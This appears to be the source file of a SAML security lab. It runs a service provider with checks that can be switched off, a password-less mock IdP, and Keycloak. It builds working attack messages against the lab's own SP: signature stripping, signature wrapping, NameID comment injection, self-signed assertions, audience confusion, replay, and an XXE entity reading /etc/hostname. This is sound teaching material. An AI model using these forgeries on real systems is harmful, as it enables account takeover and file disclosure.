// The SAML lab: the lab as a service provider (SP), with two identity
// providers. Keycloak's realm is the real one; its metadata gives its key.
// The lab's mock IdP signs with a key made at start-up and asks for no
// password, so every attack can be tried without one.
//
// Attacks start from a message the attacker could really hold (their own
// signed response, a copy of yours, one issued to another app), change it,
// and post it to the same assertion consumer service a browser uses. The SP's
// checks can be switched off one by one to see what each one stops.

import { X509Certificate } from "node:crypto";
import type { Check } from "@authscope/engine";
import * as saml from "@authscope/engine/saml";
import { RUN_ID, type Actor } from "@/shared/events";
import { config } from "./config";
import { emit } from "./events";
import { FlowError } from "./passkey";
import { describeSession } from "./session";
import {
  answerSamlRequest,
  samlRequest,
  samlRun,
  saveLastSamlResponse,
  saveSamlRequest,
  saveSamlSettings,
  seenAssertion,
  type Session,
} from "./store";
import { markFailed, recordSignIn, step } from "./telemetry";

export type SpSettings = saml.SpSettings;
export type IdpName = "mock" | "keycloak";
type StartSession = (s: Omit<Session, "idHash" | "createdAt" | "expiresAt">) => Promise<Session>;

interface Idp {
  name: IdpName;
  entityId: string;
  key: CryptoKey;
  ssoUrl: string;
}

const IDP_LANE: Record<IdpName, Actor> = { mock: "labidp", keycloak: "idp" };
const IDP_LABEL: Record<IdpName, string> = { mock: "the lab's mock IdP", keycloak: "Keycloak" };
const NAME_ID = /^[A-Za-z0-9._@-]{1,64}$/;

export function parseSamlSettings(v: unknown): SpSettings {
  const o = (v && typeof v === "object" ? v : {}) as Record<string, unknown>;
  return Object.fromEntries(Object.entries(saml.SAFE_SP).map(([k, d]) => [k, typeof o[k] === "boolean" ? o[k] : d])) as unknown as SpSettings;
}

// ---------- The two IdPs ----------

const g = globalThis as unknown as { __authscopeMockIdp?: Promise<CryptoKeyPair>; __authscopeKeycloakIdp?: { at: number; idp: Promise<Idp> } };

/** The mock IdP's key pair, made once per process (and kept across dev reloads). */
const mockKeys = () => (g.__authscopeMockIdp ??= saml.rsaKeyPair());

async function mockIdp(): Promise<Idp> {
  return { name: "mock", entityId: config.saml.mock.entityId, key: (await mockKeys()).publicKey, ssoUrl: config.saml.mock.ssoUrl };
}

/** Keycloak's entity ID, SSO endpoint and signing key, from its metadata, cached for 5 minutes. */
async function keycloakIdp(): Promise<Idp> {
  const cached = g.__authscopeKeycloakIdp;
  if (cached && Date.now() - cached.at < 5 * 60_000) return cached.idp;
  const idp = (async (): Promise<Idp> => {
    const r = await fetch(config.saml.keycloak.metadataUrl, { signal: AbortSignal.timeout(4000) });
    if (!r.ok) throw new Error(`metadata: HTTP ${r.status}`);
    const md = saml.parseIdpMetadata(await r.text());
    if (!md.certificates[0] || !md.ssoRedirect) throw new Error("the metadata has no signing certificate or redirect endpoint");
    const spki = new X509Certificate(Buffer.from(md.certificates[0], "base64")).publicKey.export({ type: "spki", format: "der" });
    const key = await crypto.subtle.importKey("spki", spki, { name: "RSASSA-PKCS1-v1_5", hash: "SHA-256" }, true, ["verify"]);
    return { name: "keycloak", entityId: md.entityId, key, ssoUrl: md.ssoRedirect };
  })();
  g.__authscopeKeycloakIdp = { at: Date.now(), idp };
  idp.catch(() => (g.__authscopeKeycloakIdp = undefined));
  return idp;
}

async function idpByName(name: IdpName): Promise<Idp> {
  if (name === "mock") return mockIdp();
  try {
    return await keycloakIdp();
  } catch (e) {
    throw new FlowError(502, `Keycloak's SAML metadata didn't load (${(e as Error).message}). Is the cluster up?`);
  }
}

/** The IdP a response says it's from. An unknown issuer gets the mock's context, and the issuer check refuses it. */
async function idpForIssuer(issuer?: string): Promise<Idp> {
  const mock = await mockIdp();
  if (!issuer || issuer === mock.entityId) return mock;
  try {
    const kc = await keycloakIdp();
    if (kc.entityId === issuer) return kc;
  } catch {
    /* no Keycloak: the issuer check below will refuse */
  }
  return mock;
}

// ---------- What the diagram shows of a message ----------

const pretty = (xml: string) => xml.replace(/></g, ">\n<").slice(0, 8000);

function summarize(xml: string): Record<string, unknown> {
  try {
    const r = saml.parseResponse(xml);
    return {
      response: { id: r.id, issuer: r.issuer, destination: r.destination, inResponseTo: r.inResponseTo ?? "(none: unsolicited)" },
      assertions: r.assertions.map((a) => ({
        id: a.id,
        nameId: a.nameId !== a.nameIdFirstText ? `${a.nameId} (a comment splits it after "${a.nameIdFirstText}")` : a.nameId,
        audience: a.audiences.join(", "),
        recipient: a.recipient,
        validUntil: a.notOnOrAfter ? new Date(a.notOnOrAfter).toISOString() : undefined,
        signed: Boolean(a.signature),
      })),
      xml: pretty(xml),
    };
  } catch (e) {
    return { note: (e as Error).message, xml: pretty(xml) };
  }
}

function worst(checks: Check[]): "pass" | "warn" | "fail" {
  return checks.some((c) => c.status === "fail") ? "fail" : checks.some((c) => c.status === "warn") ? "warn" : "pass";
}

// ---------- SP-initiated sign-in ----------

/** Builds an AuthnRequest, remembers its ID, and returns the IdP URL to send the browser to. */
export function startSaml(runId: string, idpName: IdpName) {
  return step("saml.start", { "authscope.run": runId }, async () => {
    emit({ runId, from: "browser", to: "app", kind: "request", label: "GET /api/saml/start", payload: { idp: IDP_LABEL[idpName] } });
    const idp = await idpByName(idpName);
    const id = saml.samlId();
    const xml = saml.authnRequestXml({ id, issueInstant: new Date(), destination: idp.ssoUrl, acsUrl: config.saml.acsUrl, issuer: config.saml.spEntityId });
    await saveSamlRequest({ id, runId, idp: idpName, expiresAt: Date.now() + 10 * 60_000 });
    const url = `${idp.ssoUrl}?${new URLSearchParams({ SAMLRequest: await saml.encodeRedirect(xml), RelayState: runId })}`;
    emit({
      runId,
      from: "app",
      to: "browser",
      kind: "response",
      label: `302 to ${IDP_LABEL[idpName]}: an AuthnRequest, deflated into the URL`,
      status: "pass",
      payload: {
        binding: "HTTP-Redirect: raw DEFLATE, then base64, in SAMLRequest",
        authnRequest: pretty(xml),
        remembered: `request ${id}, for 10 minutes: the response must name it in InResponseTo`,
        RelayState: "this run's ID, which comes back with the response",
      },
    });
    emit({ runId, from: "browser", to: IDP_LANE[idpName], kind: "request", label: "GET the IdP's SSO endpoint with SAMLRequest", payload: { url: url.replace(/SAMLRequest=[^&]+/, "SAMLRequest=…") } });
    return { url };
  });
}

// ---------- The mock IdP ----------

/** Issues a signed response from the mock IdP. Options let the attacks ask for what an attacker could get. */
export async function mockIssue(o: { nameId: string; inResponseTo?: string; audience?: string; recipient?: string; signer?: CryptoKeyPair }): Promise<string> {
  const keys = o.signer ?? (await mockKeys());
  const now = Date.now();
  const assertion = saml.assertionXml({
    id: saml.samlId(),
    issuer: config.saml.mock.entityId,
    nameId: o.nameId,
    audience: o.audience ?? config.saml.spEntityId,
    recipient: o.recipient ?? config.saml.acsUrl,
    inResponseTo: o.inResponseTo,
    issueInstant: new Date(now),
    notBefore: new Date(now - 30_000),
    notOnOrAfter: new Date(now + 5 * 60_000),
    sessionIndex: saml.samlId(),
    attributes: { email: [`${o.nameId.split("@")[0]}@lab-idp.example`] },
  });
  const signed = await saml.signAssertion(assertion, keys.privateKey, keys.publicKey);
  return saml.responseXml({ id: saml.samlId(), issuer: config.saml.mock.entityId, destination: o.recipient ?? config.saml.acsUrl, inResponseTo: o.inResponseTo, issueInstant: new Date(now), assertion: signed });
}

/** What the mock IdP's sign-in page needs: the request it answers (checked against the SP it knows) and the run. */
export async function mockIdpRequest(samlRequest: string | null, relayState: string | null): Promise<{ requestId?: string; runId?: string }> {
  const runId = relayState && RUN_ID.test(relayState) ? relayState : undefined;
  if (!samlRequest) {
    if (runId) emit({ runId, from: "browser", to: "labidp", kind: "request", label: "GET the mock IdP's sign-in page, with no request (IdP-initiated)" });
    return { runId };
  }
  const xml = await saml.decodeRedirect(samlRequest).catch(() => {
    throw new FlowError(400, "That SAMLRequest doesn't decode.");
  });
  const req = saml.parseAuthnRequest(xml);
  // The IdP's own check: it only answers SPs it knows, at the ACS URL they registered.
  if (req.issuer !== config.saml.spEntityId || req.acsUrl !== config.saml.acsUrl) {
    throw new FlowError(400, `The mock IdP doesn't know this SP (${req.issuer}) or its ACS URL (${req.acsUrl}).`);
  }
  if (runId) {
    emit({ runId, from: "browser", to: "labidp", kind: "request", label: "The mock IdP decodes the AuthnRequest", status: "pass", payload: { id: req.id, issuer: req.issuer, acs: `${req.acsUrl} (registered: the IdP posts only there)` } });
  }
  return { requestId: req.id, runId };
}

/** The mock IdP "signs in" the name typed (no password: it's a mock) and returns the response to post. */
export function mockIdpRespond(samlRequest: string | null, relayState: string | null, nameId: unknown) {
  return step("saml.mock-idp", {}, async () => {
    if (typeof nameId !== "string" || !NAME_ID.test(nameId)) throw new FlowError(400, "A name: letters, digits, dots, dashes, underscores or @, up to 64.");
    const { requestId, runId } = await mockIdpRequest(samlRequest, relayState);
    const xml = await mockIssue({ nameId, inResponseTo: requestId });
    if (runId) {
      emit({
        runId,
        from: "labidp",
        to: "browser",
        kind: "response",
        label: `Signs an assertion for ${nameId}; the page posts it to the SP`,
        status: "pass",
        payload: { binding: "HTTP-POST: base64 XML in a form field, submitted by script", ...summarize(xml) },
      });
    }
    return { xml, relayState: runId ?? "" };
  });
}

// ---------- The assertion consumer service ----------

export interface Consumed {
  accepted: boolean;
  subject?: string;
  runId?: string;
  refusedBy?: Check;
}

/**
 * Everything the SP does with a posted response: find the run and the request
 * it answers, pick the IdP by issuer, run the checks, keep a replay record,
 * and (for a real browser) start a session.
 */
export function consumeResponse(
  xml: string,
  relayState: string | undefined,
  o: { from: Actor; settings?: SpSettings; nowOffsetMs?: number; startSession?: StartSession; capture?: boolean },
) {
  return step("saml.acs", { "authscope.attack": o.from === "attacker" ? "saml" : "none" }, async (): Promise<Consumed> => {
    let peek: saml.ParsedResponse | undefined;
    try {
      peek = saml.parseResponse(xml);
    } catch {
      /* the checks report why */
    }
    const inResponseTo = peek?.inResponseTo ?? peek?.assertions[0]?.confirmationInResponseTo;
    const request = inResponseTo ? await samlRequest(inResponseTo) : undefined;
    const runId = request?.runId ?? (relayState && RUN_ID.test(relayState) ? relayState : undefined);
    if (!runId) throw new FlowError(400, "The response answers no request of this SP, and its RelayState names no run.");

    const settings = o.settings ?? parseSamlSettings((await samlRun(runId)).settings);
    const idp = await idpForIssuer(peek?.issuer ?? peek?.assertions[0]?.issuer);
    emit({
      runId,
      from: o.from,
      to: "app",
      kind: o.from === "attacker" ? "attack" : "request",
      label: `POST /api/saml/acs (SAMLResponse${o.from === "attacker" ? ", as the attacker sends it" : ""})`,
      status: o.from === "attacker" ? "warn" : undefined,
      payload: summarize(xml),
    });

    const result = await saml.evaluateResponse(
      xml,
      {
        idpEntityId: idp.entityId,
        idpKey: idp.key,
        spEntityId: config.saml.spEntityId,
        acsUrl: config.saml.acsUrl,
        now: Date.now() + (o.nowOffsetMs ?? 0),
        requestPending: inResponseTo ? Boolean(request) : undefined,
      },
      settings,
    );
    let checks = result.checks;
    let refusedBy = result.refusedBy;
    if (result.accepted) {
      const a = result.assertion!;
      const seenBefore = await seenAssertion(a.id || `${result.response!.id}/no-id`, Math.max(a.notOnOrAfter ?? 0, Date.now() + 10 * 60_000));
      const replay = saml.checkReplay(settings.replayCache, seenBefore, a.id);
      checks = [...checks, replay];
      if (seenBefore && settings.replayCache) refusedBy = replay;
    }
    const accepted = result.accepted && !refusedBy;
    if (o.nowOffsetMs) checks = [{ id: "clock", label: "The SP's clock", status: "info", detail: `moved ${Math.round(o.nowOffsetMs / 60_000)} minutes ahead: "an hour later"` }, ...checks];
    emit({
      runId,
      from: "app",
      to: "app",
      kind: "note",
      label: accepted ? "Checks the response: accepted" : `Checks the response: refused at "${refusedBy!.label}"`,
      status: accepted ? worst(checks) : o.from === "attacker" ? "pass" : "fail",
      checks,
      payload: { settings: Object.fromEntries(Object.entries(settings).map(([k, v]) => [k, v ? "on" : "OFF"])) },
    });

    if (!accepted) {
      markFailed(refusedBy!.label);
      recordSignIn("saml", o.from === "attacker" ? "failure" : "rejected", undefined, o.from === "attacker" ? "saml" : undefined);
      emit({ runId, from: "app", to: o.from, kind: "response", label: `403: refused (${refusedBy!.label})`, status: o.from === "attacker" ? "pass" : "fail", payload: { why: refusedBy!.detail } });
      return { accepted: false, runId, refusedBy };
    }

    if (inResponseTo) await answerSamlRequest(inResponseTo);
    const subject = result.subject!;
    if (o.from === "attacker") {
      recordSignIn("saml", "success", undefined, "saml");
      emit({ runId, from: "app", to: "attacker", kind: "response", label: `Signed in as ${subject}, in the attacker's browser`, status: "fail", checks: checks.filter((c) => c.status === "fail" || c.status === "warn") });
      return { accepted: true, subject, runId };
    }
    if (o.capture) await saveLastSamlResponse(runId, xml, settings);
    const session = o.startSession ? await o.startSession({ method: "saml", subject, verifiedPerson: false }) : undefined;
    recordSignIn("saml", "success");
    emit({
      runId,
      from: "app",
      to: "browser",
      kind: "response",
      label: `Signed in as ${subject} by SAML (Set-Cookie: session)`,
      status: worst(checks),
      payload: { ...(session ? describeSession(session) : {}), attributes: result.assertion!.attributes, idp: IDP_LABEL[idp.name] },
    });
    return { accepted: true, subject, runId };
  });
}

// ---------- Attacks ----------

export type SamlAttack = "unsigned" | "wrap" | "comment" | "own-key" | "audience" | "replay" | "expired" | "xxe";
export const SAML_ATTACKS: readonly SamlAttack[] = ["unsigned", "wrap", "comment", "own-key", "audience", "replay", "expired", "xxe"];

/** The attacker signs in like anyone: the SP sends a request, and the IdP answers it for the attacker's own account. */
async function attackersOwnResponse(runId: string, nameId: string): Promise<string> {
  const id = saml.samlId();
  await saveSamlRequest({ id, runId, idp: "mock", expiresAt: Date.now() + 10 * 60_000 });
  const xml = await mockIssue({ nameId, inResponseTo: id });
  emit({
    runId,
    from: "labidp",
    to: "attacker",
    kind: "attack",
    label: `Signs in at the IdP as ${nameId}, the attacker's own account, and keeps the signed response`,
    status: "info",
    payload: { how: "an ordinary sign-in; the browser's developer tools or a proxy show the SAMLResponse before it's posted", ...summarize(xml) },
  });
  return xml;
}

const stripSignatures = (xml: string) => xml.replace(/<ds:Signature[\s\S]*?<\/ds:Signature>/g, "");
const setNameId = (xml: string, from: string, to: string) => xml.replace(`>${from}</saml:NameID>`, `>${to}</saml:NameID>`);

export function samlAttack(runId: string, attack: SamlAttack, settings: SpSettings) {
  return step("saml.attack", { "authscope.run": runId, "authscope.attack": `saml-${attack}` }, async () => {
    await saveSamlSettings(runId, settings);
    const say = (label: string, payload?: Record<string, unknown>) => emit({ runId, from: "attacker", to: "attacker", kind: "attack", label, status: "warn", payload });
    let xml: string;
    let target = "admin";
    let nowOffsetMs: number | undefined;

    switch (attack) {
      case "unsigned": {
        const own = await attackersOwnResponse(runId, "mallory");
        xml = setNameId(stripSignatures(own), "mallory", "admin");
        say("Deletes the signature and changes NameID to admin", { change: "<ds:Signature> removed; NameID mallory → admin" });
        break;
      }
      case "wrap": {
        const own = await attackersOwnResponse(runId, "mallory");
        const signed = own.match(/<saml:Assertion[\s\S]*<\/saml:Assertion>/)![0];
        const evil = stripSignatures(signed).replace(/ID="[^"]+"/, `ID="${saml.samlId()}"`).replace(">mallory</saml:NameID>", ">admin</saml:NameID>");
        xml = own.replace("<saml:Assertion", `${evil}<saml:Assertion`);
        say("Copies the assertion, makes the copy say admin, and puts it first", {
          change: "an unsigned assertion for admin, with a new ID, ahead of the signed one for mallory; the signature still verifies, because what it covers is untouched",
        });
        break;
      }
      case "comment": {
        const own = await attackersOwnResponse(runId, "admin.evil");
        xml = own.replace(">admin.evil</saml:NameID>", ">admin<!---->.evil</saml:NameID>");
        say("Puts a comment inside the NameID: admin<!---->.evil", {
          why: "canonicalization drops comments, so the signature still verifies; an SP that reads only the first text node sees admin",
          account: "the attacker registered admin.evil at the IdP, an ordinary account",
        });
        break;
      }
      case "own-key": {
        const id = saml.samlId();
        await saveSamlRequest({ id, runId, idp: "mock", expiresAt: Date.now() + 10 * 60_000 });
        xml = await mockIssue({ nameId: "admin", inResponseTo: id, signer: await saml.rsaKeyPair() });
        say("Writes an assertion for admin and signs it with the attacker's own key, put in KeyInfo", {
          issuer: `${config.saml.mock.entityId} (claimed)`,
          why: "an SP that verifies with the key inside the message checks only that the message agrees with itself",
        });
        break;
      }
      case "audience": {
        xml = await mockIssue({ nameId: "admin", audience: config.saml.otherSp.entityId, recipient: config.saml.otherSp.acsUrl });
        emit({
          runId,
          from: "labidp",
          to: "attacker",
          kind: "attack",
          label: "Gets admin's response to another app that trusts the same IdP",
          status: "info",
          payload: { how: "admin signed in to other-app.example, which the attacker runs or has broken into", audience: config.saml.otherSp.entityId },
        });
        say("Posts it to this SP instead");
        break;
      }
      case "replay":
      case "expired": {
        const last = (await samlRun(runId)).lastResponse;
        if (!last) throw new FlowError(409, "Sign in with SAML first: the attacker replays the response your browser posted.");
        xml = last;
        target = "";
        if (attack === "expired") nowOffsetMs = 60 * 60_000;
        say(attack === "replay" ? "Posts a copy of your last SAML response" : "An hour later, posts a copy of your last SAML response", {
          where: "browser history, a proxy or server log, a shared computer: a POSTed form is easy to copy",
        });
        break;
      }
      case "xxe": {
        const own = await attackersOwnResponse(runId, "mallory");
        xml = `<!DOCTYPE samlp:Response [<!ENTITY who SYSTEM "file:///etc/hostname">]>${own.replace(">mallory</saml:NameID>", ">&who;</saml:NameID>")}`;
        say("Adds a DOCTYPE that declares an external entity, and uses it in NameID", {
          why: "a parser that resolves it would put a server file in the NameID (XXE); the lab has no setting that allows it",
        });
        break;
      }
    }

    const r = await consumeResponse(xml, runId, { from: "attacker", settings, nowOffsetMs });
    const takenOver = r.accepted && (target ? r.subject === target : true);
    return { attack, accepted: r.accepted, subject: r.subject, takenOver, refusedBy: r.refusedBy?.label };
  });
}

/** The SP's own metadata, for IdPs that import it. */
export function spMetadata(): string {
  return (
    `<md:EntityDescriptor xmlns:md="urn:oasis:names:tc:SAML:2.0:metadata" entityID="${config.saml.spEntityId}">` +
    `<md:SPSSODescriptor AuthnRequestsSigned="false" WantAssertionsSigned="true" protocolSupportEnumeration="urn:oasis:names:tc:SAML:2.0:protocol">` +
    `<md:NameIDFormat>urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified</md:NameIDFormat>` +
    `<md:AssertionConsumerService Binding="urn:oasis:names:tc:SAML:2.0:bindings:HTTP-POST" Location="${config.saml.acsUrl}" index="0" isDefault="true"/>` +
    `</md:SPSSODescriptor></md:EntityDescriptor>`
  );
}

export { saveSamlSettings };
